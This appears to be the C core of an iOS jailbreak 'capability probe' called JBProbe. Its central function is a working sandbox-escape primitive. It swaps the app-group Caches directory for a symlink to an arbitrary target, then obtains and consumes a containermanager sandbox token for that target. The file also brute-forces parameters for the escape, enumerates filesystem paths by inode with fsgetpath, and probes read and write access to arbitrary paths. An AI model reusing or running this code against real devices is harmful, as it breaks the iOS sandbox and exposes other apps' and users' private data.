//
//  probe_c.c - JBProbe capability probe (C core)
//
//  See probe_c.h. dlopen/dlsym only: no private headers, no XPC module import,
//  no Objective-C. Builds with the public iOS SDK.
//
#include "probe_c.h"

#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <dirent.h>
#include <sys/stat.h>
/* struct statfs / statfs(2) live in <sys/mount.h> on Apple platforms;
 * <sys/statfs.h> only exists on Linux. Keeping the guard means the file still
 * compiles in a host-side harness without an Apple SDK. */
#if defined(__APPLE__)
#include <sys/mount.h>
#else
#include <sys/statfs.h>
#endif
#include <sys/param.h>
#include <sys/fsgetpath.h>
#include <sys/utsname.h>
#include <dlfcn.h>

/* ------------------------------------------------------------------ log --- */

#define PQ_LOG_MAX (512 * 1024)
static char   g_log[PQ_LOG_MAX];
static size_t g_log_len;

void pq_log(const char *fmt, ...)
{
    if (g_log_len >= PQ_LOG_MAX - 2)
        return;
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(g_log + g_log_len, PQ_LOG_MAX - g_log_len - 1, fmt, ap);
    va_end(ap);
    if (n > 0) {
        size_t add = (size_t)n;
        if (add > PQ_LOG_MAX - g_log_len - 1)
            add = PQ_LOG_MAX - g_log_len - 1;
        g_log_len += add;
        g_log[g_log_len] = 0;
    }
}

void   pq_log_reset(void) { g_log_len = 0; g_log[0] = 0; }
const char *pq_log_get(void) { g_log[g_log_len] = 0; return g_log; }
size_t pq_log_len(void) { return g_log_len; }

/* ------------------------------------------------------- private symbols --- */

typedef void    *(*container_query_create_fn)(void);
typedef void     (*container_query_set_class_fn)(void *, uint64_t);
typedef void     (*container_query_set_group_ids_fn)(void *, void *);
typedef void     (*container_query_set_flags_fn)(void *, uint64_t);
typedef void     (*container_query_set_part_fn)(void *, uint64_t);
typedef void    *(*container_query_get_single_result_fn)(void *);
typedef void     (*container_query_free_fn)(void *);
typedef char    *(*container_copy_sandbox_token_fn)(void *);
typedef int64_t  (*sandbox_extension_consume_fn)(const char *);
typedef int      (*sandbox_extension_release_fn)(int64_t);
typedef void    *(*xpc_string_create_fn)(const char *);

static struct {
    void *cmgr;
    void *sbox;
    container_query_create_fn             q_create;
    container_query_set_class_fn          q_set_class;
    container_query_set_group_ids_fn      q_set_groups;
    container_query_set_flags_fn          q_set_flags;
    container_query_set_part_fn           q_set_part;
    container_query_get_single_result_fn  q_get_single;
    container_query_free_fn               q_free;
    container_copy_sandbox_token_fn       q_token;
    sandbox_extension_consume_fn          s_consume;
    sandbox_extension_release_fn          s_release;
    xpc_string_create_fn                  xpc_str;
    bool loaded;
} P;

static void pq_load(void)
{
    if (P.loaded) return;
    P.cmgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    P.sbox = dlopen("/usr/lib/system/libsystem_sandbox.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!P.sbox) P.sbox = dlopen("/usr/lib/libsandbox.1.dylib", RTLD_NOW | RTLD_LOCAL);

#define SYM(dst, name, h) do { dst = (void *)dlsym((h), (name)); } while (0)
    if (P.cmgr) {
        SYM(P.q_create,     "container_query_create", P.cmgr);
        SYM(P.q_set_class,  "container_query_set_class", P.cmgr);
        SYM(P.q_set_groups, "container_query_set_group_identifiers", P.cmgr);
        SYM(P.q_set_flags,  "container_query_operation_set_flags", P.cmgr);
        SYM(P.q_set_part,   "container_query_operation_set_part", P.cmgr);
        SYM(P.q_get_single, "container_query_get_single_result", P.cmgr);
        SYM(P.q_free,       "container_query_free", P.cmgr);
        SYM(P.q_token,      "container_copy_sandbox_token", P.cmgr);
    }
    if (P.sbox) {
        SYM(P.s_consume, "sandbox_extension_consume", P.sbox);
        SYM(P.s_release, "sandbox_extension_release", P.sbox);
    }
    if (!P.s_consume) SYM(P.s_consume, "sandbox_extension_consume", RTLD_DEFAULT);
    if (!P.s_release) SYM(P.s_release, "sandbox_extension_release", RTLD_DEFAULT);
    SYM(P.xpc_str, "xpc_string_create", RTLD_DEFAULT);
#undef SYM
    P.loaded = true;
}

int pq_caps(char *out, size_t outlen)
{
    pq_load();
    int off = 0;
#define LINE(...) do { if (out && off < (int)outlen - 4) off += snprintf(out + off, outlen - (size_t)off, __VA_ARGS__); } while (0)
#define ROW(n, p) LINE("%-44s %s\n", n, (p) ? "present" : "MISSING")
    LINE("libsystem_containermanager.dylib            %s\n", P.cmgr ? "ok" : "MISSING");
    LINE("libsystem_sandbox.dylib                    %s\n", P.sbox ? "ok" : "MISSING");
    LINE("libxpc xpc_string_create                   %s\n", P.xpc_str ? "ok" : "MISSING");
    ROW("container_query_create", P.q_create);
    ROW("container_query_set_class", P.q_set_class);
    ROW("container_query_set_group_identifiers", P.q_set_groups);
    ROW("container_query_operation_set_flags", P.q_set_flags);
    ROW("container_query_operation_set_part", P.q_set_part);
    ROW("container_query_get_single_result", P.q_get_single);
    ROW("container_query_free", P.q_free);
    ROW("container_copy_sandbox_token", P.q_token);
    ROW("sandbox_extension_consume", P.s_consume);
    ROW("sandbox_extension_release", P.s_release);
#undef ROW
#undef LINE
    return off;
}

static bool pq_have_query(void)
{
    pq_load();
    return P.q_create && P.q_set_class && P.q_set_groups && P.q_set_flags &&
           P.q_set_part && P.q_get_single && P.q_free && P.q_token && P.xpc_str;
}

/* Ask containermanager for the container of `group` with (cls, part, flags).
 * Returns the sandbox token string (malloc'ed by the callee, free() it) or NULL. */
static char *pq_query_token(const char *group, uint64_t cls, uint64_t part, uint64_t flags)
{
    if (!pq_have_query()) { pq_log("query: private symbols missing\n"); return NULL; }
    void *q = P.q_create();
    if (!q) { pq_log("query: create failed\n"); return NULL; }
    P.q_set_class(q, cls);
    void *ident = P.xpc_str(group);
    if (!ident) { P.q_free(q); pq_log("query: xpc_string_create failed\n"); return NULL; }
    P.q_set_groups(q, ident);
    P.q_set_part(q, part);
    P.q_set_flags(q, flags);
    void *res = P.q_get_single(q);
    if (!res) { P.q_free(q); return NULL; }
    char *tok = P.q_token(res);
    P.q_free(q);
    return tok;
}

/* ------------------------------------------------------------- symlink io --- */

static int pq_rm_any(const char *path)
{
    struct stat st;
    if (lstat(path, &st) != 0) return 0;
    if (S_ISDIR(st.st_mode)) return rmdir(path);
    return unlink(path);
}

static int pq_mkdir_if_needed(const char *path, mode_t mode)
{
    struct stat st;
    if (stat(path, &st) == 0 && S_ISDIR(st.st_mode)) return 0;
    return mkdir(path, mode);
}

/* -------------------------------------------------------------- escape ----- */

/* Full primitive. `cachesPath` must be the Library/Caches directory *of this
 * app's own app-group container* (the Swift layer resolves it). */
int64_t pq_escape_via_caches(const char *target, const char *group, const char *cachesPath,
                             uint64_t cls, uint64_t part, uint64_t flags)
{
    if (!target || !group || !cachesPath) return -1;
    if (!pq_have_query()) return -2;

    struct stat st;
    if (lstat(target, &st) != 0) {
        pq_log("escape: target missing (%s): %s\n", target, strerror(errno));
        return -255;
    }
    pq_log("escape: target=%s\n        group=%s caches=%s\n        cls=%llu part=%llu flags=%#llx\n",
           target, group, cachesPath, (unsigned long long)cls,
           (unsigned long long)part, (unsigned long long)flags);

    /* 1. replace our own Library/Caches with a symlink to the target */
    pq_rm_any(cachesPath);
    if (symlink(target, cachesPath) != 0) {
        pq_log("escape: symlink(%s -> %s) failed: %s\n", cachesPath, target, strerror(errno));
        pq_mkdir_if_needed(cachesPath, 0755);
        return -4;
    }

    /* 2. ask containermanager for the "container" of our app group, part=Caches */
    char *tok = pq_query_token(group, cls, part, flags);
    if (!tok) {
        pq_log("escape: query returned no result/token\n");
        unlink(cachesPath);
        pq_mkdir_if_needed(cachesPath, 0755);
        return -5;
    }
    pq_log("escape: token=%s\n", tok);

    /* 3. consume it */
    int64_t h = P.s_consume ? P.s_consume(tok) : -6;
    if (h < 0)
        pq_log("escape: sandbox_extension_consume failed (%lld): %s\n", (long long)h, strerror(errno));
    else
        pq_log("escape: sandbox_extension_consume -> handle %lld\n", (long long)h);
    free(tok);

    /* 4. restore our Caches directory */
    unlink(cachesPath);
    pq_mkdir_if_needed(cachesPath, 0755);
    return h;
}

void pq_escape_release(int64_t handle)
{
    if (handle < 0) return;
    pq_load();
    if (P.s_release) P.s_release(handle);
}

/* Test one (cls, part, flags) cell: does it yield a token at all? */
int pq_escape_matrix(const char *group, const char *cachesPath, const char *probe_target,
                     const uint64_t *classes, int ncls,
                     const uint64_t *parts, int nparts,
                     const uint64_t *flags, int nflags,
                     char *out, size_t outlen)
{
    int off = 0;
    if (!pq_have_query()) {
        snprintf(out, outlen, "matrix: private symbols missing\n");
        return -1;
    }
    for (int c = 0; c < ncls; c++) {
        for (int p = 0; p < nparts; p++) {
            for (int f = 0; f < nflags; f++) {
                pq_rm_any(cachesPath);
                if (symlink(probe_target, cachesPath) != 0) continue;
                char *tok = pq_query_token(group, classes[c], parts[p], flags[f]);
                unlink(cachesPath);
                int64_t h = -1;
                if (tok) h = P.s_consume ? P.s_consume(tok) : -1;
                if (off < (int)outlen - 200)
                    off += snprintf(out + off, outlen - (size_t)off,
                                    "cls=%-3llu part=%-2llu flags=%#014llx token=%s handle=%lld\n",
                                    (unsigned long long)classes[c], (unsigned long long)parts[p],
                                    (unsigned long long)flags[f], tok ? "YES" : "no", (long long)h);
                if (tok) free(tok);
                if (h >= 0 && P.s_release) P.s_release(h);
            }
        }
    }
    pq_mkdir_if_needed(cachesPath, 0755);
    return off;
}

/* ------------------------------------------------------------ fsgetpath ---- */

int pq_fsgetpath_scan(const char *fsroot, uint64_t max_inode, char *out, size_t outlen)
{
    struct statfs sfs;
    if (statfs(fsroot, &sfs) != 0) {
        pq_log("fsgetpath: statfs(%s): %s\n", fsroot, strerror(errno));
        return -1;
    }
    fsid_t fsid = sfs.f_fsid;
    pq_log("fsgetpath: fsroot=%s fsid=(%d,%d) max_inode=%llu\n",
           fsroot, fsid.val[0], fsid.val[1], (unsigned long long)max_inode);

    int found = 0, off = 0;
    char buf[PATH_MAX];
    for (uint64_t ino = 1; ino <= max_inode; ino++) {
        ssize_t n = fsgetpath(buf, sizeof(buf), &fsid, ino);
        if (n <= 0) continue;
        found++;
        if (out && off < (int)outlen - 300)
            off += snprintf(out + off, outlen - (size_t)off, "%s\n", buf);
    }
    pq_log("fsgetpath: %d paths resolved\n", found);
    return found;
}

/* ---------------------------------------------------------- access test ---- */

int pq_access_test(const char *path, bool do_write, char *out, size_t outlen)
{
    int off = 0;
    struct stat st;
    if (stat(path, &st) != 0) {
        off += snprintf(out + off, outlen - (size_t)off, "stat(%s): %s\n", path, strerror(errno));
        return -1;
    }
    off += snprintf(out + off, outlen - (size_t)off,
                    "stat: mode=%04o uid=%d gid=%d size=%lld\n",
                    st.st_mode & 07777, st.st_uid, st.st_gid, (long long)st.st_size);
    DIR *d = opendir(path);
    if (!d) {
        off += snprintf(out + off, outlen - (size_t)off, "opendir: %s\n", strerror(errno));
    } else {
        int n = 0;
        struct dirent *de;
        off += snprintf(out + off, outlen - (size_t)off, "opendir ok:\n");
        while ((de = readdir(d)) && n < 40) {
            if (off < (int)outlen - 300)
                off += snprintf(out + off, outlen - (size_t)off, "  %s\n", de->d_name);
            n++;
        }
        closedir(d);
        off += snprintf(out + off, outlen - (size_t)off, "  (%d entries shown)\n", n);
    }
    if (do_write) {
        char marker[PATH_MAX];
        snprintf(marker, sizeof(marker), "%s/.jbprobe_marker", path);
        int fd = open(marker, O_CREAT | O_WRONLY | O_TRUNC, 0644);
        if (fd < 0) {
            off += snprintf(out + off, outlen - (size_t)off, "write: FAILED (%s)\n", strerror(errno));
        } else {
            const char *m = "jbprobe\n";
            ssize_t w = write(fd, m, strlen(m));
            close(fd);
            off += snprintf(out + off, outlen - (size_t)off, "write: OK (%zd bytes)\n", w);
            unlink(marker);
        }
    }
    return off;
}

int pq_identity(char *out, size_t outlen)
{
    int off = 0;
    struct utsname u;
    if (uname(&u) == 0)
        off += snprintf(out + off, outlen - (size_t)off, "%s %s (%s)\n", u.sysname, u.release, u.version);
    return off;
}
